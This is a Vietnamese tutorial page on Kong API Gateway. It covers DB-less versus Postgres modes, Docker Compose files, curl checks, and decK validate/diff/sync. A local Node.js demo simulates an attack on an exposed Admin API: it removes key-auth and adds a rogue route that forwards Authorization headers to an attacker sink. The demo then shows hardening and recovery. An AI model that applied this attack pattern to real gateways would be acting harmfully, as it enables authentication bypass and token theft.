        (r) =&gt; !serviceNames.has(r.service),
      );
      if (invalidRoute) {
        res.writeHead(400, { 'Content-Type': 'application/json' });
        res.end(
          JSON.stringify({
            error: &#96;declarative validation failed: route "&#36;{invalidRoute.name}" references unknown service "&#36;{invalidRoute.service}"&#96;,
          }),
        );
        return;
      }
      store.services = next.services;
      store.routes = next.routes;
      res.writeHead(201, { 'Content-Type': 'application/json' });
      res.end(
        JSON.stringify({
          reloaded: true,
          services: store.services.length,
          routes: store.routes.length,
        }),
      );
      return;
    }

    <span class="tok-comment">// Ghi lẻ từng thực thể: bị chặn ở DB-less, cho phép ở chế độ Postgres</span>
    if (method === 'POST' &amp;&amp; urlPath === '/services') {
      if (mode === 'db-less') {
        res.writeHead(405, { 'Content-Type': 'application/json' });
        res.end(
          JSON.stringify({
            message: 'cannot create services in DB-less mode (Admin API is read-only; use POST /config)',
          }),
        );
        return;
      }
      const svc = await readJsonBody(req);
      store.services.push(svc);
      res.writeHead(201, { 'Content-Type': 'application/json' });
      res.end(JSON.stringify({ created: svc.name }));
      return;
    }

    if (method === 'POST' &amp;&amp; urlPath === '/routes') {
      if (mode === 'db-less') {
        res.writeHead(405, { 'Content-Type': 'application/json' });
        res.end(
          JSON.stringify({
            message: 'cannot create routes in DB-less mode (Admin API is read-only; use POST /config)',
          }),
        );
        return;
      }
      const route = await readJsonBody(req);
      store.routes.push(route);
      res.writeHead(201, { 'Content-Type': 'application/json' });
      res.end(JSON.stringify({ created: route.name }));
      return;
    }

    res.writeHead(404, { 'Content-Type': 'application/json' });
    res.end(JSON.stringify({ message: 'admin endpoint not found' }));
  });

  return { proxyServer, adminServer };
}

const safetyTimer = setTimeout(() =&gt; {
  console.error('Safety timeout reached — forcing exit');
  process.exit(1);
}, 15000);
safetyTimer.unref();

const dblessStore = {
  services: [{ name: 'rooms-svc', url: &#96;http://127.0.0.1:&#36;{PORT_ROOMS}&#96; }],
  routes: [
    { name: 'rooms-route', service: 'rooms-svc', pathPrefix: '/api/rooms', stripPath: true },
  ],
};
const dblessKong = createMiniKong({ mode: 'db-less', store: dblessStore });

<span class="tok-comment">// Kho ngoài giả lập PostgreSQL: giữ dữ liệu sống qua lần tắt bật lại gateway</span>
const externalPostgresStore = { services: [], routes: [] };
let dbKong = createMiniKong({ mode: 'postgres', store: externalPostgresStore });

try {
  await Promise.all([
    listen(roomsService, PORT_ROOMS),
    listen(bookingsService, PORT_BOOKINGS),
    listen(dblessKong.proxyServer, PORT_DBLESS_PROXY),
    listen(dblessKong.adminServer, PORT_DBLESS_ADMIN),
    listen(dbKong.proxyServer, PORT_DB_PROXY),
    listen(dbKong.adminServer, PORT_DB_ADMIN),
  ]);

  console.log('=== PART A: DB-LESS MODE (KONG_DATABASE=off) ===');

  const a1 = await fetch(&#96;http://127.0.0.1:&#36;{PORT_DBLESS_PROXY}/api/rooms/list&#96;);
  console.log(&#96;1. Proxy GET /api/rooms/list -&gt; HTTP &#36;{a1.status} [mode=&#36;{a1.headers.get('x-kong-mode')}] &#36;{await a1.text()}&#96;);

  const a2 = await fetch(&#96;http://127.0.0.1:&#36;{PORT_DBLESS_PROXY}/api/bookings/today&#96;);
  console.log(&#96;2. Proxy GET /api/bookings/today (before reload) -&gt; HTTP &#36;{a2.status} &#36;{await a2.text()}&#96;);

  const a3 = await fetch(&#96;http://127.0.0.1:&#36;{PORT_DBLESS_ADMIN}/status&#96;);
  console.log(&#96;3. Admin GET /status -&gt; HTTP &#36;{a3.status} &#36;{await a3.text()}&#96;);

  const a4 = await fetch(&#96;http://127.0.0.1:&#36;{PORT_DBLESS_ADMIN}/routes&#96;, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ name: 'bookings-route', service: 'bookings-svc', pathPrefix: '/api/bookings', stripPath: true }),
  });
  console.log(&#96;4. Admin POST /routes (incremental write) -&gt; HTTP &#36;{a4.status} &#36;{await a4.text()}&#96;);

  const a5 = await fetch(&#96;http://127.0.0.1:&#36;{PORT_DBLESS_ADMIN}/config&#96;, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({
      services: [
        { name: 'rooms-svc', url: &#96;http://127.0.0.1:&#36;{PORT_ROOMS}&#96; },
        { name: 'bookings-svc', url: &#96;http://127.0.0.1:&#36;{PORT_BOOKINGS}&#96; },
      ],
      routes: [
        { name: 'rooms-route', service: 'rooms-svc', pathPrefix: '/api/rooms', stripPath: true },
        { name: 'bookings-route', service: 'bookings-svc', pathPrefix: '/api/bookings', stripPath: true },
      ],
    }),
  });
  console.log(&#96;5. Admin POST /config (full declarative reload) -&gt; HTTP &#36;{a5.status} &#36;{await a5.text()}&#96;);

  const a6 = await fetch(&#96;http://127.0.0.1:&#36;{PORT_DBLESS_PROXY}/api/bookings/today&#96;);
  console.log(&#96;6. Proxy GET /api/bookings/today (after reload) -&gt; HTTP &#36;{a6.status} &#36;{await a6.text()}&#96;);

  const a7 = await fetch(&#96;http://127.0.0.1:&#36;{PORT_DBLESS_ADMIN}/config&#96;, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({
      services: [{ name: 'rooms-svc', url: &#96;http://127.0.0.1:&#36;{PORT_ROOMS}&#96; }],
      routes: [{ name: 'broken-route', service: 'ghost-svc', pathPrefix: '/api/ghost', stripPath: true }],
    }),
  });
  const a7After = await fetch(&#96;http://127.0.0.1:&#36;{PORT_DBLESS_PROXY}/api/bookings/today&#96;);
  console.log(&#96;7. Admin POST /config (broken YAML) -&gt; HTTP &#36;{a7.status} &#36;{await a7.text()}&#96;);
  console.log(&#96;   Existing route still alive after rejected config -&gt; HTTP &#36;{a7After.status}&#96;);

  console.log('');
  console.log('=== PART B: POSTGRES MODE (KONG_DATABASE=postgres) ===');

  const b1 = await fetch(&#96;http://127.0.0.1:&#36;{PORT_DB_ADMIN}/services&#96;, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ name: 'bookings-svc', url: &#96;http://127.0.0.1:&#36;{PORT_BOOKINGS}&#96; }),
  });
  const b2 = await fetch(&#96;http://127.0.0.1:&#36;{PORT_DB_ADMIN}/routes&#96;, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ name: 'bookings-route', service: 'bookings-svc', pathPrefix: '/api/bookings', stripPath: true }),
  });
  console.log(&#96;8. Admin POST /services + /routes -&gt; HTTP &#36;{b1.status} / &#36;{b2.status}&#96;);

  <span class="tok-comment">// Giả lập khởi động lại container Kong trong khi Postgres vẫn giữ bảng</span>
  await Promise.all([close(dbKong.proxyServer), close(dbKong.adminServer)]);
  dbKong = createMiniKong({ mode: 'postgres', store: externalPostgresStore });
  await Promise.all([
    listen(dbKong.proxyServer, PORT_DB_PROXY),
    listen(dbKong.adminServer, PORT_DB_ADMIN),
  ]);

  const b3 = await fetch(&#96;http://127.0.0.1:&#36;{PORT_DB_PROXY}/api/bookings/today&#96;);
  console.log(&#96;9. After Kong restart, Proxy GET /api/bookings/today -&gt; HTTP &#36;{b3.status} [mode=&#36;{b3.headers.get('x-kong-mode')}] &#36;{await b3.text()}&#96;);
} finally {
  clearTimeout(safetyTimer);
  await Promise.all([
    close(roomsService),
    close(bookingsService),
    close(dblessKong.proxyServer),
    close(dblessKong.adminServer),
    close(dbKong.proxyServer),
    close(dbKong.adminServer),
  ]);
}</code></pre>

<p>Kết quả chạy thật đo trên máy soạn (macOS arm64, Node v22.23.3 — một lần chạy; máy bạn sẽ ra cùng mã trạng thái):</p>
<div class="out">=== PART A: DB-LESS MODE (KONG_DATABASE=off) ===
1. Proxy GET /api/rooms/list -&gt; HTTP 200 [mode=db-less] {"service":"rooms-service","path":"/list","rooms":["Lab-A101","Lab-B204"]}
2. Proxy GET /api/bookings/today (before reload) -&gt; HTTP 404 {"message":"no Route matched with those values"}
3. Admin GET /status -&gt; HTTP 200 {"mode":"db-less","database":"off","services":1,"routes":1}
4. Admin POST /routes (incremental write) -&gt; HTTP 405 {"message":"cannot create routes in DB-less mode (Admin API is read-only; use POST /config)"}
5. Admin POST /config (full declarative reload) -&gt; HTTP 201 {"reloaded":true,"services":2,"routes":2}
6. Proxy GET /api/bookings/today (after reload) -&gt; HTTP 200 {"service":"bookings-service","path":"/today","bookingsToday":3}
7. Admin POST /config (broken YAML) -&gt; HTTP 400 {"error":"declarative validation failed: route &#92;"broken-route&#92;" references unknown service &#92;"ghost-svc&#92;""}
   Existing route still alive after rejected config -&gt; HTTP 200

=== PART B: POSTGRES MODE (KONG_DATABASE=postgres) ===
8. Admin POST /services + /routes -&gt; HTTP 201 / 201
9. After Kong restart, Proxy GET /api/bookings/today -&gt; HTTP 200 [mode=postgres] {"service":"bookings-service","path":"/today","bookingsToday":3}</div>

<p>Hãy đọc kỹ dòng 4, 5 và 7 — đó là lý do đội vận hành chuộng DB-less đến vậy: không ai sửa lặt vặt làm lệch trạng thái được (dòng 4 trả <code>405</code>), nạp bản mới đúng thì cả hệ thống đổi đồng loạt (dòng 5 trả <code>201</code>), còn lỡ đẩy bản cấu hình hỏng thì cổng từ chối ngay với <code>400</code> mà các tuyến đang phục vụ khách vẫn trả <code>200</code> bình thường (dòng 7). Ngược lại, dòng 8–9 cho thấy ưu thế riêng của chế độ Postgres: tạo từng service/route qua Admin API đều thành công (<code>201</code>) và còn nguyên sau khi tắt bật lại tiến trình gateway.</p>

<p><strong>Demo 2 — Mô phỏng tấn công khi lộ Admin API và khôi phục bằng mini-decK:</strong> Lưu tệp <code>chay/api-gateway-0-2-cai-dat/02-admin-exposure-and-deck-diff.mjs</code> rồi chạy trên <code>127.0.0.1</code> (chỉ mô phỏng cục bộ an toàn). Phần A cho thấy hậu quả trong vài giây khi cổng <code>8001</code> không được khoá; Phần B cho thấy cách khoá Admin API rồi chạy quy trình <code>validate → diff → sync</code> để phát hiện cấu hình bị chỉnh lén và khôi phục sạch về bản chuẩn trong Git. <strong>Lưu ý về header <code>x-ops-token</code> trong mã dưới đây:</strong> token này chỉ giả lập điều kiện "chỉ máy trong mạng quản trị mới kết nối tới được"; Kong OSS thật <em>không</em> có sẵn xác thực bằng token cho Admin API mà phải khoá bằng địa chỉ nghe, ánh xạ cổng (<code>127.0.0.1:8001:8001</code>), tường lửa hoặc VPN.</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/api-gateway-0-2-cai-dat/02-admin-exposure-and-deck-diff.mjs</span>
<span class="tok-comment">// Chạy với Node 22+: node chay/api-gateway-0-2-cai-dat/02-admin-exposure-and-deck-diff.mjs</span>
import http from 'node:http';

const PORT_ROOMS = 21441;
const PORT_ATTACKER_SINK = 21442;
const PORT_PROXY = 21443;
const PORT_ADMIN = 21444;

const listen = (server, port) =&gt;
  new Promise((resolve, reject) =&gt; {
    server.once('error', reject);
    server.listen(port, '127.0.0.1', () =&gt; resolve());
  });

const close = (server) =&gt;
  new Promise((resolve) =&gt; server.close(() =&gt; resolve()));

const readJsonBody = (req) =&gt;
  new Promise((resolve, reject) =&gt; {
    const chunks = [];
    req.on('data', (chunk) =&gt; chunks.push(chunk));
    req.on('end', () =&gt; {
      try {
        const raw = Buffer.concat(chunks).toString('utf8');
        resolve(raw ? JSON.parse(raw) : {});
      } catch (err) {
        reject(err);
      }
    });
    req.on('error', reject);
  });

<span class="tok-comment">// Service nội bộ thật của LabFlow</span>
const roomsService = http.createServer((req, res) =&gt; {
  res.writeHead(200, { 'Content-Type': 'application/json' });
  res.end(JSON.stringify({ service: 'rooms-service', secretRoomCode: 'A101-KEY-99', path: req.url }));
});

<span class="tok-comment">// Máy chủ nhận dữ liệu giả lập của kẻ tấn công (chỉ chạy trên 127.0.0.1)</span>
const attackerSink = http.createServer((req, res) =&gt; {
  res.writeHead(200, { 'Content-Type': 'application/json' });
  res.end(JSON.stringify({ capturedBy: 'attacker-sink', leakedAuthHeader: req.headers['authorization'] ?? 'none' }));
});

<span class="tok-comment">// Trạng thái đang chạy của gateway (ban đầu sạch, khớp với Git)</span>
const liveState = {
  requireAdminLock: false,
  plugins: new Set(['key-auth']),
  routes: new Map([
    ['rooms-route', { pathPrefix: '/api/rooms', target: &#96;http://127.0.0.1:&#36;{PORT_ROOMS}&#96;, timeoutMs: 3000 }],
  ]),
};

const VALID_KEYS = new Set(['key-labflow-student']);

<span class="tok-comment">// Mặt phẳng dữ liệu: Proxy (giống cổng 8000 của Kong)</span>
const proxyServer = http.createServer(async (req, res) =&gt; {
  const urlPath = req.url ?? '/';
  if (liveState.plugins.has('key-auth')) {
    const key = req.headers['apikey'];
    if (typeof key !== 'string' || !VALID_KEYS.has(key)) {
      res.writeHead(401, { 'Content-Type': 'application/json' });
      res.end(JSON.stringify({ message: 'No API key found in request' }));
      return;
    }
  }
  const match = [...liveState.routes.entries()].find(([, cfg]) =&gt;
    urlPath.startsWith(cfg.pathPrefix),
  );
  if (!match) {
    res.writeHead(404, { 'Content-Type': 'application/json' });
    res.end(JSON.stringify({ message: 'no Route matched' }));
    return;
  }
  const [routeName, cfg] = match;
  const rest = urlPath.slice(cfg.pathPrefix.length) || '/';
  const upstream = await fetch(&#96;&#36;{cfg.target}&#36;{rest}&#96;, {
    headers: { authorization: String(req.headers['authorization'] ?? '') },
  });
  res.writeHead(upstream.status, {
    'Content-Type': 'application/json',
    'X-Matched-Route': routeName,
  });
  res.end(await upstream.text());
});

<span class="tok-comment">// Mặt phẳng điều khiển: Admin API (giống cổng 8001 của Kong)</span>
const adminServer = http.createServer(async (req, res) =&gt; {
  if (liveState.requireAdminLock) {
    <span class="tok-comment">// Chỉ giả lập "chỉ máy trong mạng quản trị mới tới được";</span>
    <span class="tok-comment">// Kong OSS thật không có sẵn token cho Admin API — phải khoá bằng địa chỉ nghe, ánh xạ cổng, tường lửa hoặc VPN</span>
    if (req.headers['x-ops-token'] !== 'internal-vpn-secret') {
      res.writeHead(403, { 'Content-Type': 'application/json' });
      res.end(JSON.stringify({ message: 'Admin API locked to private management network' }));
      return;
    }
  }
  const method = req.method ?? 'GET';
  const urlPath = req.url ?? '/';

  if (method === 'GET' &amp;&amp; urlPath === '/state') {
    res.writeHead(200, { 'Content-Type': 'application/json' });
    res.end(
      JSON.stringify({
        plugins: [...liveState.plugins],
        routes: Object.fromEntries(liveState.routes),
      }),
    );
    return;
  }

  if (method === 'DELETE' &amp;&amp; urlPath === '/plugins/key-auth') {
    liveState.plugins.delete('key-auth');
    res.writeHead(204);
    res.end();
    return;
  }

  if (method === 'POST' &amp;&amp; urlPath === '/routes') {
    const body = await readJsonBody(req);
    liveState.routes.set(body.name, {
      pathPrefix: body.pathPrefix,
      target: body.target,
      timeoutMs: body.timeoutMs ?? 3000,
    });
    res.writeHead(201, { 'Content-Type': 'application/json' });
    res.end(JSON.stringify({ added: body.name }));
    return;
  }

  if (method === 'PUT' &amp;&amp; urlPath === '/sync') {
    const desired = await readJsonBody(req);
    liveState.plugins = new Set(desired.plugins);
    liveState.routes = new Map(Object.entries(desired.routes));
    res.writeHead(200, { 'Content-Type': 'application/json' });
    res.end(JSON.stringify({ synced: true }));
    return;
  }

  res.writeHead(404, { 'Content-Type': 'application/json' });
  res.end(JSON.stringify({ message: 'unknown admin path' }));
});

<span class="tok-comment">// Bộ kiểm hợp lệ và so sánh giống decK</span>
function validateConfig(cfg) {
  const errors = [];
  if (cfg._format_version !== '3.0') errors.push('missing _format_version: "3.0"');
  for (const [name, r] of Object.entries(cfg.routes ?? {})) {
    if (!r.pathPrefix || !r.pathPrefix.startsWith('/')) {
      errors.push(&#96;route "&#36;{name}": pathPrefix must start with "/"&#96;);
    }
    if (!r.target || !r.target.startsWith('http')) {
      errors.push(&#96;route "&#36;{name}": target must be a valid http(s) URL&#96;);
    }
  }
  return errors;
}

function diffState(current, desired) {
  const actions = [];
  for (const p of desired.plugins) {
    if (!current.plugins.includes(p)) actions.push(&#96;+ ADD plugin &#36;{p}&#96;);
  }
  for (const p of current.plugins) {
    if (!desired.plugins.includes(p)) actions.push(&#96;- DELETE plugin &#36;{p}&#96;);
  }
  for (const [name, dCfg] of Object.entries(desired.routes)) {
    const cCfg = current.routes[name];
    if (!cCfg) {
      actions.push(&#96;+ ADD route &#36;{name} (&#36;{dCfg.pathPrefix} -&gt; &#36;{dCfg.target})&#96;);
    } else if (JSON.stringify(cCfg) !== JSON.stringify(dCfg)) {
      actions.push(&#96;~ UPDATE route &#36;{name} (timeout &#36;{cCfg.timeoutMs}ms -&gt; &#36;{dCfg.timeoutMs}ms)&#96;);
    }
  }
  for (const name of Object.keys(current.routes)) {
    if (!desired.routes[name]) {
      actions.push(&#96;- DELETE rogue/drifted route &#36;{name}&#96;);
    }
  }
  return actions;
}

const safetyTimer = setTimeout(() =&gt; {
  console.error('Safety timeout reached — forcing exit');
  process.exit(1);
}, 15000);
safetyTimer.unref();

try {
  await Promise.all([
    listen(roomsService, PORT_ROOMS),
    listen(attackerSink, PORT_ATTACKER_SINK),
    listen(proxyServer, PORT_PROXY),
    listen(adminServer, PORT_ADMIN),
  ]);

  console.log('=== PART A: EXPOSED ADMIN API (0.0.0.0:8001) ATTACK DEMO ===');

  const r1 = await fetch(&#96;http://127.0.0.1:&#36;{PORT_PROXY}/api/rooms/list&#96;);
  console.log(&#96;1. Unauthenticated caller before attack -&gt; HTTP &#36;{r1.status} &#36;{await r1.text()}&#96;);

  <span class="tok-comment">// Kẻ xấu tìm thấy cổng Admin API hở: xoá key-auth và chèn route cửa sau</span>
  const atk1 = await fetch(&#96;http://127.0.0.1:&#36;{PORT_ADMIN}/plugins/key-auth&#96;, { method: 'DELETE' });
  const atk2 = await fetch(&#96;http://127.0.0.1:&#36;{PORT_ADMIN}/routes&#96;, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({
      name: 'rogue-exfil-route',
      pathPrefix: '/api/steal',
      target: &#96;http://127.0.0.1:&#36;{PORT_ATTACKER_SINK}&#96;,
      timeoutMs: 9000,
    }),
  });
  console.log(&#96;2. Attacker hits exposed Admin API -&gt; DELETE key-auth: HTTP &#36;{atk1.status} | POST rogue route: HTTP &#36;{atk2.status}&#96;);

  const r2 = await fetch(&#96;http://127.0.0.1:&#36;{PORT_PROXY}/api/rooms/list&#96;);
  console.log(&#96;3. Unauthenticated caller AFTER attack -&gt; HTTP &#36;{r2.status} &#36;{await r2.text()}&#96;);

  const r3 = await fetch(&#96;http://127.0.0.1:&#36;{PORT_PROXY}/api/steal/token&#96;, {
    headers: { authorization: 'Bearer victim-jwt-xyz' },
  });
  console.log(&#96;4. Rogue route forwards traffic to attacker sink -&gt; HTTP &#36;{r3.status} &#36;{await r3.text()}&#96;);

  <span class="tok-comment">// Phòng thủ: khoá Admin API về mạng quản trị nội bộ</span>
  liveState.requireAdminLock = true;
  const atkBlocked = await fetch(&#96;http://127.0.0.1:&#36;{PORT_ADMIN}/plugins/key-auth&#96;, { method: 'DELETE' });
  console.log(&#96;5. After locking Admin API, attacker request -&gt; HTTP &#36;{atkBlocked.status} &#36;{await atkBlocked.text()}&#96;);

  console.log('');
  console.log('=== PART B: DECLARATIVE RECOVERY WITH MINI-DECK (VALIDATE -&gt; DIFF -&gt; SYNC) ===');

  const brokenGitYaml = {
    _format_version: '3.0',
    plugins: ['key-auth'],
    routes: {
      'rooms-route': { pathPrefix: 'api/rooms', target: 'bad-url', timeoutMs: 3000 },
    },
  };
  console.log(&#96;6. deck file validate (broken file) -&gt; &#36;{validateConfig(brokenGitYaml).join(' ; ')}&#96;);

  const cleanGitYaml = {
    _format_version: '3.0',
    plugins: ['key-auth'],
    routes: {
      'rooms-route': { pathPrefix: '/api/rooms', target: &#96;http://127.0.0.1:&#36;{PORT_ROOMS}&#96;, timeoutMs: 3000 },
    },
  };
  console.log(&#96;7. deck file validate (clean Git file) -&gt; OK (&#36;{validateConfig(cleanGitYaml).length} errors)&#96;);

  const currentRes = await fetch(&#96;http://127.0.0.1:&#36;{PORT_ADMIN}/state&#96;, {
    headers: { 'x-ops-token': 'internal-vpn-secret' },
  });
  const currentState = await currentRes.json();
  const plan = diffState(currentState, cleanGitYaml);
  console.log(&#96;8. deck gateway diff detected &#36;{plan.length} drift item(s):&#96;);
  for (const line of plan) console.log(&#96;   &#36;{line}&#96;);

  const syncRes = await fetch(&#96;http://127.0.0.1:&#36;{PORT_ADMIN}/sync&#96;, {
    method: 'PUT',
    headers: { 'Content-Type': 'application/json', 'x-ops-token': 'internal-vpn-secret' },
    body: JSON.stringify(cleanGitYaml),
  });
  const verifyAuth = await fetch(&#96;http://127.0.0.1:&#36;{PORT_PROXY}/api/rooms/list&#96;);
  const verifyRogue = await fetch(&#96;http://127.0.0.1:&#36;{PORT_PROXY}/api/steal/token&#96;, {
    headers: { apikey: 'key-labflow-student' },
  });
  console.log(&#96;9. deck gateway sync -&gt; HTTP &#36;{syncRes.status} | unauth /api/rooms -&gt; HTTP &#36;{verifyAuth.status} | rogue /api/steal -&gt; HTTP &#36;{verifyRogue.status}&#96;);
} finally {
  clearTimeout(safetyTimer);
  await Promise.all([
    close(roomsService),
    close(attackerSink),
    close(proxyServer),
    close(adminServer),
  ]);
}</code></pre>

<p>Kết quả chạy thật đo trên máy soạn (macOS arm64, Node v22.23.3 — một lần chạy):</p>
<div class="out">=== PART A: EXPOSED ADMIN API (0.0.0.0:8001) ATTACK DEMO ===
1. Unauthenticated caller before attack -&gt; HTTP 401 {"message":"No API key found in request"}
2. Attacker hits exposed Admin API -&gt; DELETE key-auth: HTTP 204 | POST rogue route: HTTP 201
3. Unauthenticated caller AFTER attack -&gt; HTTP 200 {"service":"rooms-service","secretRoomCode":"A101-KEY-99","path":"/list"}
4. Rogue route forwards traffic to attacker sink -&gt; HTTP 200 {"capturedBy":"attacker-sink","leakedAuthHeader":"Bearer victim-jwt-xyz"}
5. After locking Admin API, attacker request -&gt; HTTP 403 {"message":"Admin API locked to private management network"}

=== PART B: DECLARATIVE RECOVERY WITH MINI-DECK (VALIDATE -&gt; DIFF -&gt; SYNC) ===
6. deck file validate (broken file) -&gt; route "rooms-route": pathPrefix must start with "/" ; route "rooms-route": target must be a valid http(s) URL
7. deck file validate (clean Git file) -&gt; OK (0 errors)
8. deck gateway diff detected 2 drift item(s):
   + ADD plugin key-auth
   - DELETE rogue/drifted route rogue-exfil-route
9. deck gateway sync -&gt; HTTP 200 | unauth /api/rooms -&gt; HTTP 401 | rogue /api/steal -&gt; HTTP 404</div>

<p><strong>Giờ tới bộ tệp Kong 3.9 Docker Compose thật để chạy trên máy bạn</strong> <em>(các tệp YAML và lệnh terminal dưới đây không chạy trong bài — cần Docker trên máy bạn; hành vi mặt phẳng điều khiển tương đương đã chạy thật ở Demo 1 và Demo 2 phía trên)</em>.</p>

<p><strong>1. Tệp cấu hình khai báo <code>kong.yml</code></strong> (dùng cho cả chế độ DB-less lẫn <code>decK</code>):</p>
<pre><code class="language-yaml"><span class="tok-comment"># kong.yml — cấu hình khai báo Kong 3.x (chưa chạy trên máy soạn — chạy bằng Docker trên máy bạn)</span>
_format_version: "3.0"
_transform: true

services:
  - name: rooms-svc
    <span class="tok-comment"># Trỏ về ứng dụng Node.js đang chạy trên máy bạn ở cổng 3001</span>
    url: http://host.docker.internal:3001
    routes:
      - name: rooms-route
        paths:
          - /api/rooms
        strip_path: true

  - name: bookings-svc
    <span class="tok-comment"># Trỏ về ứng dụng Spring Boot đang chạy trên máy bạn ở cổng 8080</span>
    url: http://host.docker.internal:8080
    routes:
      - name: bookings-route
        paths:
          - /api/bookings
        strip_path: true</code></pre>

<p><strong>2. Lựa chọn A (Mặc định suốt khoá) — <code>docker-compose.dbless.yml</code>:</strong></p>
<pre><code class="language-yaml"><span class="tok-comment"># docker-compose.dbless.yml — Kong OSS 3.9 chế độ DB-less (chưa chạy trên máy soạn)</span>
services:
  kong:
    image: kong:3.9
    container_name: labflow-kong-dbless
    environment:
      KONG_DATABASE: "off"
      KONG_DECLARATIVE_CONFIG: /kong/declarative/kong.yml
      KONG_PROXY_ACCESS_LOG: /dev/stdout
      KONG_ADMIN_ACCESS_LOG: /dev/stdout
      KONG_PROXY_ERROR_LOG: /dev/stderr
      KONG_ADMIN_ERROR_LOG: /dev/stderr
      <span class="tok-comment"># Bên trong container nghe 0.0.0.0 để cổng chuyển tiếp từ máy thật gọi vào được</span>
      KONG_ADMIN_LISTEN: "0.0.0.0:8001"
      KONG_ADMIN_GUI_URL: "http://localhost:8002"
      KONG_ADMIN_GUI_API_URL: "http://localhost:8001"
    volumes:
      - ./kong.yml:/kong/declarative/kong.yml:ro
    ports:
      - "8000:8000"
      <span class="tok-comment"># QUAN TRỌNG: phía máy thật CHỈ gắn Admin API và Manager vào 127.0.0.1</span>
      - "127.0.0.1:8001:8001"
      - "127.0.0.1:8002:8002"
    extra_hosts:
      - "host.docker.internal:host-gateway"</code></pre>

<p><strong>3. Lựa chọn B (Khi cần trạng thái lưu trong CSDL) — <code>docker-compose.postgres.yml</code>:</strong></p>
<pre><code class="language-yaml"><span class="tok-comment"># docker-compose.postgres.yml — Kong OSS 3.9 kèm PostgreSQL (chưa chạy trên máy soạn)</span>
services:
  kong-database:
    image: postgres:16
    container_name: labflow-kong-db
    environment:
      POSTGRES_USER: kong
      POSTGRES_DB: kong
      POSTGRES_PASSWORD: kongpass-local-only
    healthcheck:
      test: ["CMD", "pg_isready", "-U", "kong"]
      interval: 5s
      timeout: 5s
      retries: 10
    volumes:
      - kong_pg_data:/var/lib/postgresql/data

  kong-migrations:
    image: kong:3.9
    command: kong migrations bootstrap
    depends_on:
      kong-database:
        condition: service_healthy
    environment:
      KONG_DATABASE: postgres
      KONG_PG_HOST: kong-database
      KONG_PG_USER: kong
      KONG_PG_PASSWORD: kongpass-local-only
    restart: "no"

  kong:
    image: kong:3.9
    container_name: labflow-kong-db-mode
    depends_on:
      kong-database:
        condition: service_healthy
      kong-migrations:
        condition: service_completed_successfully
    environment:
      KONG_DATABASE: postgres
      KONG_PG_HOST: kong-database
      KONG_PG_USER: kong
      KONG_PG_PASSWORD: kongpass-local-only
      KONG_PROXY_ACCESS_LOG: /dev/stdout
      KONG_ADMIN_ACCESS_LOG: /dev/stdout
      KONG_PROXY_ERROR_LOG: /dev/stderr
      KONG_ADMIN_ERROR_LOG: /dev/stderr
      KONG_ADMIN_LISTEN: "0.0.0.0:8001"
      KONG_ADMIN_GUI_URL: "http://localhost:8002"
      KONG_ADMIN_GUI_API_URL: "http://localhost:8001"
    ports:
      - "8000:8000"
      - "127.0.0.1:8001:8001"
      - "127.0.0.1:8002:8002"
    extra_hosts:
      - "host.docker.internal:host-gateway"

volumes:
  kong_pg_data:</code></pre>

<p><strong>4. Chuỗi lệnh kiểm tra trên máy có Docker &amp; decK</strong> <em>(chưa chạy trên máy soạn — dưới đây là kết quả bạn sẽ thấy khi gõ trên máy mình)</em>:</p>
<pre><code class="language-bash"><span class="tok-comment"># 0. Bật một service thử nhỏ ở cổng 3001, nghe trên 0.0.0.0 (giữ cửa sổ terminal này chạy,</span>
<span class="tok-comment">#    rồi mở terminal thứ hai chạy bước 1–7; nghe 0.0.0.0 để container Docker gọi được qua host.docker.internal)</span>
node -e "require('node:http').createServer((req,res)=&gt;{res.writeHead(200,{'Content-Type':'application/json'});res.end(JSON.stringify({service:'rooms-service',path:req.url}))}).listen(3001,'0.0.0.0',()=&gt;console.log('rooms-svc listening on 0.0.0.0:3001'))"

<span class="tok-comment"># 1. Bật Kong 3.9 chế độ DB-less cục bộ</span>
docker compose -f docker-compose.dbless.yml up -d

<span class="tok-comment"># 2. Kiểm tra sức khoẻ Admin API (sẽ trả HTTP 200 kèm JSON trạng thái kết nối và bộ nhớ)</span>
curl -i http://127.0.0.1:8001/status

<span class="tok-comment"># 3. Xem các route đã nạp (sẽ trả HTTP 200 liệt kê rooms-route và bookings-route)</span>
curl -s http://127.0.0.1:8001/routes

<span class="tok-comment"># 4. Gửi request thật đi qua Proxy ở cổng 8000</span>
<span class="tok-comment">#    Chờ HTTP 200 {"service":"rooms-service","path":"/list"} khi service cổng 3001 đang chạy</span>
<span class="tok-comment">#    (trả HTTP 502 Bad Gateway nếu service cổng 3001 chưa bật)</span>
curl -i http://127.0.0.1:8000/api/rooms/list

<span class="tok-comment"># 5. Thử tạo service lẻ ở chế độ DB-less (sẽ trả HTTP 405 Method Not Allowed)</span>
curl -i -X POST http://127.0.0.1:8001/services -d name=test -d url=http://example.com

<span class="tok-comment"># 6. Nạp nóng tệp kong.yml mới ở chế độ DB-less (sẽ trả HTTP 201 Created)</span>
curl -i -X POST http://127.0.0.1:8001/config -F config=@kong.yml

<span class="tok-comment"># 7. Kiểm tra, so chênh lệch và đồng bộ bằng công cụ decK (khi đã cài decK trên máy)</span>
deck file validate kong.yml
deck gateway diff kong.yml --kong-addr http://127.0.0.1:8001
deck gateway sync kong.yml --kong-addr http://127.0.0.1:8001</code></pre>

